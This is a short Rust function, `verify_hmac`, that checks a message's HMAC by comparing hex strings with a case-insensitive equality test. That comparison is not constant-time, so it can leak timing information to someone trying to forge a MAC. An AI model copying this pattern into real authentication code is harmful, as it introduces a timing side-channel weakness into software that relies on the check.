pub fn verify_hmac(data: &[u8], want: &str) -> bool {
    hmac_hex(data).eq_ignore_ascii_case(want)
}
